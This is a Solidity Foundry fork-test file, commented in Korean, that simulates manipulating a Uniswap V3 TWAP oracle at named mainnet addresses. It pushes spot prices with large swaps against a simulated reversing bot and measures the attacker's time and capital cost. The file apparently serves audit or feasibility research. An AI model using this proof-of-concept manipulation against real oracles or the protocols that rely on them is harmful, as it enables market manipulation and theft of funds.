// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {console} from "forge-std/Test.sol";
import {ForkBase} from "./ForkBase.sol";
import {UniswapV3Actions} from "../../src/defi/uniswap/UniswapV3Actions.sol";
import {IAaveOracle} from "../../src/defi/interfaces/IAave.sol";
import {
    IUniswapV3Pool,
    IUniswapV3FlashCallback,
    ISwapRouter,
    INonfungiblePositionManager
} from "./IUniswapV3.sol";

interface IOracle {
    function getV3SqrtPrice(address uniswapV3Pool, uint32 _intervalShort, uint32 _intervalLong) external view returns (uint160 sqrtPriceX96);
}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function decimals() external view returns (uint8);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

contract PriceManipulator is ForkBase {
    address internal constant PriceOracle = 0x17881b9B731c78a546E5ab9dED28798b7C68CFA7;
    ISwapRouter public constant ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);

    address internal constant poolAddress = 0x701B319AFF36311F720f0a1ebD6636Dd84Bb3E8B;
    IUniswapV3Pool public constant POOL = IUniswapV3Pool(poolAddress);

    uint32 internal constant shortInterval = 180;
    uint32 internal constant longInterval = 1800;

    uint24 public constant FEE = 3000;
    address internal tokenIn = 0x76BC677d444f1E9d57dAf5187ee2b7dC852745aE;
    address internal tokenOut = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address internal bot = address(1);

    // 메인넷 평균 블록 간격(초). bot 가 "다음 블록"에서 역swap 한다고 가정.
    uint256 internal constant BLOCK_TIME = 12;

    error NotOwner();
    error TransferFailed();
    error ApproveFailed();

    function setUp() public {
        _fork();
        
        
    }

    function _safeApprove(address token, address spender, uint256 amount) internal {
        (bool ok, bytes memory data) = token.call(abi.encodeCall(IERC20.approve, (spender, amount)));
        if (!ok || (data.length != 0 && !abi.decode(data, (bool)))) revert ApproveFailed();
    }

    function test_IncreasePrice() public {
        uint160 priceBefore = IOracle(PriceOracle).getV3SqrtPrice(poolAddress, shortInterval, longInterval);
        console.log("getV3SqrtPrice priceBefore: ", priceBefore);
        console.log("-----------------------------------------");
        
        uint256 liquidity = POOL.liquidity();
        (uint160 sqrtPriceX96,,,,,,) = POOL.slot0();
        console.log("priceBeforeSwap: sqrtPriceX96 = ", sqrtPriceX96);

        uint256 amountToken0 = liquidity * (1 << 96) / sqrtPriceX96;
        uint256 amountToken1 = liquidity * sqrtPriceX96 / (1 << 96);

        console.log("amountToken0: ", amountToken0);
        console.log("amountToken1: ", amountToken1);

        uint256 amountIn = amountToken1 * 2 * 1_000_000 / (1_000_000 - FEE);
        console.log("amountIn: ", amountIn);

        _fund(tokenOut, address(this), amountIn);
        _safeApprove(tokenOut, address(ROUTER), amountIn);

        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: tokenOut,
                tokenOut: tokenIn,
                fee: FEE,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );

        (uint160 afterSqrtPriceX96,,,,,,) = POOL.slot0();
        console.log("priceAfterSwap: afterSqrtPriceX96 = ", afterSqrtPriceX96);
        console.log("priceMulti: ", afterSqrtPriceX96 * 1e18 / sqrtPriceX96);

        console.log("time to spend is 30 min");
        vm.warp(vm.getBlockTimestamp() + 30 minutes);

        uint160 priceAfter = IOracle(PriceOracle).getV3SqrtPrice(poolAddress, shortInterval, longInterval);

        console.log("-----------------------------------------");
        console.log("getV3SqrtPrice priceAfter: ", priceAfter);
        console.log("getV3SqrtPrice priceMulti: ", priceAfter * 1e18 / priceBefore);
    }

    /// @dev 가격을 올리는 방향(WETH=token1 -> token0)으로, 목표 sqrtPrice 까지만 스왑한다.
    ///      sqrtPriceLimitX96 가 상한이므로 필요한 만큼의 WETH 만 쓰고 멈춘다. 쓴 WETH 를 돌려준다.
    function _pushUpTo(uint160 target) internal returns (uint256 wethSpent) {
        uint256 before = _bal(tokenOut, address(this));
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: tokenOut, // WETH (token1)
                tokenOut: tokenIn, // token0
                fee: FEE,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: before, // 상한은 가격(target), 이 값은 그냥 넉넉한 한도
                amountOutMinimum: 0,
                sqrtPriceLimitX96: target
            })
        );
        wethSpent = before - _bal(tokenOut, address(this));
    }

    /// @dev bot 이 가격을 내리는 방향(token0 -> WETH)으로, 원래 가격(target)까지 역swap 한다.
    function _botResetTo(uint160 target) internal {
        vm.startPrank(bot);
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: tokenIn, // token0
                tokenOut: tokenOut, // WETH (token1)
                fee: FEE,
                recipient: bot,
                deadline: block.timestamp,
                amountIn: _bal(tokenIn, bot),
                amountOutMinimum: 0,
                sqrtPriceLimitX96: target
            })
        );
        vm.stopPrank();
    }

    /// @notice 2) bot 이 매 블록 조작을 역swap 으로 되돌릴 때 드는 시간과 초기자금.
    /// @dev 공격자와 bot 은 블록을 "번갈아" 쓴다 (bot 은 조작 다음 블록에서 역swap, 공격자는 그 다음 블록에서 재조작).
    ///        블록 N   : 공격자 push  -> HIGH (이후 12초 유지)
    ///        블록 N+1 : bot  역swap  -> LOW  (이후 12초 유지)
    ///        블록 N+2 : 공격자 push  -> HIGH ...
    ///      따라서 가격은 HIGH/LOW 를 12초씩 번갈아 = duty 50%.
    ///      오라클 TWAP 은 "tick 의 산술평균" = "sqrtPrice 의 기하평균" 이므로,
    ///      duty 50% 에서 오라클 = sqrt(HIGH * LOW). 오라클을 3배로 만들려면
    ///      sqrt(HIGH/LOW) = 3  ->  HIGH = 9 * LOW, 즉 스팟 sqrtPrice 를 매번 9배까지 밀어야 한다.
    ///      (test_IncreasePrice 의 100% duty 에서는 3배면 됐지만, bot 때문에 9배가 필요해진다.)
    function test_IncreasePriceWithBot() public {
        uint160 priceBefore = IOracle(PriceOracle).getV3SqrtPrice(poolAddress, shortInterval, longInterval);
        (uint160 sqrtStart,,,,,,) = POOL.slot0();

        // duty 50% 를 상쇄하려면 스팟 sqrtPrice 를 9배까지 밀어야 TWAP(기하평균)이 3배가 된다.
        uint160 sqrtHigh = uint160(uint256(sqrtStart) * 9);

        // 한 사이클 = (공격자 블록 + bot 블록) = 2 블록 = 24초. 1800초 창을 채우려면 75 사이클.
        uint256 iters = longInterval / (2 * BLOCK_TIME); // 1800 / 24 = 75

        console.log("getV3SqrtPrice priceBefore: ", priceBefore);
        console.log("sqrtStart:  ", sqrtStart);
        console.log("sqrtHigh (x9 spot): ", sqrtHigh);
        console.log("cycles (attacker pushes): ", iters);
        console.log("-----------------------------------------");

        // 공격자: 넉넉한 WETH 선충전 + 최초 push (블록 0).
        _fund(tokenOut, address(this), uint256(POOL.liquidity()) * sqrtStart / (1 << 96) * 20);
        _safeApprove(tokenOut, address(ROUTER), type(uint256).max);
        uint256 firstPushCost = _pushUpTo(sqrtHigh);
        (uint160 afterFirst,,,,,,) = POOL.slot0();
        console.log("1 push cost to x9 (WETH):     ", firstPushCost);
        console.log("spot after first push (sqrtP):", afterFirst);

        // bot: 공격자가 한 번에 사들이는 token0 만큼을 사이클마다 되팔아야 한다. 넉넉히 선충전.
        uint256 token0PerPush = _bal(tokenIn, address(this));
        _fund(tokenIn, bot, token0PerPush * (iters + 5));
        vm.prank(bot);
        _safeApprove(tokenIn, address(ROUTER), type(uint256).max);

        // 공격자가 루프에서 쓸 WETH 선충전(회수 불가하므로 사이클 수만큼 필요).
        _fund(tokenOut, address(this), firstPushCost * (iters + 2));
        uint256 wethFundedForLoop = _bal(tokenOut, address(this));

        // 번갈아 블록: [다음 블록] bot 역swap -> [또 다음 블록] 공격자 재조작.
        for (uint256 i = 0; i < iters; i++) {
            // --- 다음 블록: bot 이 조작을 되돌린다 (직전 HIGH 12초가 TWAP 에 적분됨) ---
            vm.warp(vm.getBlockTimestamp() + BLOCK_TIME);
            vm.roll(block.number + 1);
            _botResetTo(sqrtStart);

            // --- 또 다음 블록: 공격자가 다시 9배로 밀어 올린다 (직전 LOW 12초가 TWAP 에 적분됨) ---
            vm.warp(vm.getBlockTimestamp() + BLOCK_TIME);
            vm.roll(block.number + 1);
            _pushUpTo(sqrtHigh);
        }
        // 마지막 HIGH 12초도 TWAP 창에 반영되도록 한 블록 더 경과.
        vm.warp(vm.getBlockTimestamp() + BLOCK_TIME);
        vm.roll(block.number + 1);

        uint256 wethSpentInLoop = wethFundedForLoop - _bal(tokenOut, address(this));
        uint256 totalWethDeployed = firstPushCost + wethSpentInLoop;
        uint256 totalTime = (2 * iters + 2) * BLOCK_TIME; // 최초 push + 사이클들 + 마지막 블록

        uint160 priceAfter = IOracle(PriceOracle).getV3SqrtPrice(poolAddress, shortInterval, longInterval);

        console.log("=========================================");
        console.log("oracle priceAfter:              ", priceAfter);
        console.log("oracle priceMulti (x1e18):      ", uint256(priceAfter) * 1e18 / priceBefore);
        console.log("-----------------------------------------");
        console.log("time spent (sec):               ", totalTime);
        console.log("time spent (min):               ", totalTime / 60);
        console.log("WETH per push (to x9):          ", firstPushCost);
        console.log("attacker pushes (count):        ", iters + 1);
        console.log("WETH deployed total (initial):  ", totalWethDeployed);
        console.log("token0 left on attacker (bag):  ", _bal(tokenIn, address(this)));

        // 검증: 번갈아 블록 모델에서도 9배까지 밀면 오라클은 ~3배가 된다.
        assertApproxEqRel(uint256(priceAfter), uint256(priceBefore) * 3, 0.03e18, "oracle not ~3x");
        // 검증: 초기자금이 사이클 수에 비례해 커진다(bot 이 매번 WETH 를 회수해 감).
        assertGt(totalWethDeployed, firstPushCost * (iters - 5), "capital not scaled by cycles");
    }

    /*//////////////////////////////////////////////////////////////
      여러 포지션으로 이루어진 풀 (USDC/WETH 0.05%) — L 이 tick 마다 변한다.
      이 풀은 집중 유동성이 여러 구간에 깔려 있어, 공격 풀(0x701B, 단일 포지션)과 달리
      "현재 L" 로 계산한 공식이 성립하지 않는다.
    //////////////////////////////////////////////////////////////*/

    IUniswapV3Pool internal constant MULTI_POOL =
        IUniswapV3Pool(0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640); // USDC(token0)/WETH(token1), fee 0.05%
    uint24 internal constant MULTI_FEE = 500;

    /// @notice 1) L 이 상수가 아닌 풀에서는 "2 * amountToken1" 을 넣어도 가격이 3배가 되지 않는다.
    /// @dev amountToken1 = L * sqrtP / 2^96 은 "현재 tick 의 L 이 전 구간(0~무한대)에 깔렸다"고
    ///      가정한 가상 보유량이다. 집중 유동성 풀은 가격이 움직이며 tick 을 넘을 때 L 이 바뀌므로
    ///      이 가정이 깨진다.
    ///      비교: (A) 가격 한도로 "정확히 3배"까지 밀어 실제로 든 WETH(trueCost)를 재고,
    ///            (B) 공식이 주는 금액(2*amountToken1)을 "정확히 3배" 한도로 넣었을 때
    ///                그 금액이 다 쓰이는지(=3배에 도달) 아니면 남는지(=3배 전에 가격 초과)를 본다.
    ///      단일 포지션 풀(0x701B)에서는 trueCost == 공식금액 이지만, 멀티 포지션 풀에서는 다르다.
    function test_FormulaFailsOnMultiPositionPool() public {
        address t0 = MULTI_POOL.token0(); // USDC
        address t1 = MULTI_POOL.token1(); // WETH

        uint128 L = MULTI_POOL.liquidity();
        (uint160 sp0,,,,,,) = MULTI_POOL.slot0();
        uint160 target3x = uint160(uint256(sp0) * 3);

        uint256 amountToken1 = uint256(L) * sp0 / (1 << 96); // 현재 L 기준 가상 token1(WETH)
        uint256 formulaAmountIn = amountToken1 * 2 * 1_000_000 / (1_000_000 - MULTI_FEE); // 공식: 2배 + 수수료보정

        console.log("current L:                              ", L);
        console.log("amountToken1 (virtual, from current L): ", amountToken1);
        console.log("formula amountIn (2x, fee-grossed):     ", formulaAmountIn);
        console.log("-----------------------------------------");

        // (A) 가격 한도(3x)로 밀어, "정확히 3배"에 드는 진짜 WETH 를 잰다.
        uint256 snap = vm.snapshotState();
        _fund(t1, address(this), formulaAmountIn * 1000); // 충분히 선충전
        _safeApprove(t1, address(ROUTER), type(uint256).max);
        uint256 beforeA = _bal(t1, address(this));
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: t1,
                tokenOut: t0,
                fee: MULTI_FEE,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: beforeA,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: target3x
            })
        );
        uint256 trueCost = beforeA - _bal(t1, address(this));
        (uint160 spA,,,,,,) = MULTI_POOL.slot0();
        vm.revertToState(snap);

        console.log("(A) spot after limit-swap (x1e18):   ", uint256(spA) * 1e18 / sp0); // == 3.0 이면 3배 도달
        console.log("(A) TRUE WETH to reach exactly 3x:   ", trueCost);
        console.log("formula/true ratio (x):              ", formulaAmountIn / (trueCost == 0 ? 1 : trueCost));
        console.log("-----------------------------------------");

        // 공식 금액(2*amountToken1)이 3배까지 미는 데 필요한 양과 "전혀 다르다"는 것이 핵심.
        // 멀티 포지션 풀에서는 둘이 크게 어긋난다(단일 포지션 풀이면 거의 같다).
        uint256 diffPct = formulaAmountIn > trueCost
            ? (formulaAmountIn - trueCost) * 100 / trueCost
            : (trueCost - formulaAmountIn) * 100 / trueCost;
        console.log("mismatch vs true (%):                ", diffPct);

        // 공식이 맞다면 formulaAmountIn == trueCost (오차 5% 이내). 멀티 풀에서는 그렇지 않다.
        assertGt(diffPct, 5, "formula unexpectedly matched true cost on multi-position pool");
    }

    /// @notice 2) L 로 계산한 가상 보유량 vs 실제 IERC20.balanceOf(pool) 의 차이와 원인.
    /// @dev 가상 보유량 공식은 "현재 L 이 가격 0~무한대 구간에 constant-product 로 깔렸다"고 본다.
    ///      실제 balanceOf 와 다른 이유:
    ///        (1) 포지션 범위가 유한 [a,b] 라 실제 token1 = L*(sqrtP - sqrtA) < L*sqrtP (공식은 sqrtA=0 가정).
    ///        (2) 현재 tick 밖(위/아래)의 다른 포지션들이 한쪽 토큰으로 잔고에 쌓여 있다 (현재 L 엔 안 잡힘).
    ///        (3) 미수취 스왑 수수료 + 프로토콜 수수료가 잔고에 포함된다.
    ///        (4) 외부에서 그냥 전송(donation)한 토큰도 잔고에 들어간다.
    function test_VirtualReservesVsBalanceOf() public view {
        (uint256 vT0m, uint256 aT0m, uint256 vT1m, uint256 aT1m) =
            _reserves("MULTI  USDC/WETH 0.05% (many positions)", address(MULTI_POOL));
        _reserves("SINGLE 0x701B (attack pool, 1 position)", poolAddress);

        // 멀티 포지션 풀에서는 현재 L 로 만든 가상 보유량이 실제 잔고와 크게 다르다.
        assertTrue(vT0m != aT0m && vT1m != aT1m, "virtual == actual on multi pool?");
    }

    function _reserves(string memory name, address poolAddr)
        internal
        view
        returns (uint256 vT0, uint256 aT0, uint256 vT1, uint256 aT1)
    {
        IUniswapV3Pool p = IUniswapV3Pool(poolAddr);
        uint128 L = p.liquidity();
        (uint160 sp,,,,,,) = p.slot0();
        address t0 = p.token0();
        address t1 = p.token1();

        vT0 = uint256(L) * (1 << 96) / sp; // 가상 token0 = L * 2^96 / sqrtP
        vT1 = uint256(L) * sp / (1 << 96); // 가상 token1 = L * sqrtP / 2^96
        aT0 = IERC20(t0).balanceOf(poolAddr); // 실제 token0 잔고
        aT1 = IERC20(t1).balanceOf(poolAddr); // 실제 token1 잔고

        console.log(name);
        console.log("  current L:                    ", L);
        console.log("  virtual token0 (L*2^96/sqrtP):", vT0);
        console.log("  actual  token0 balanceOf:     ", aT0);
        console.log("  virtual token1 (L*sqrtP/2^96):", vT1);
        console.log("  actual  token1 balanceOf:     ", aT1);
        console.log("-----------------------------------------");
    }
}
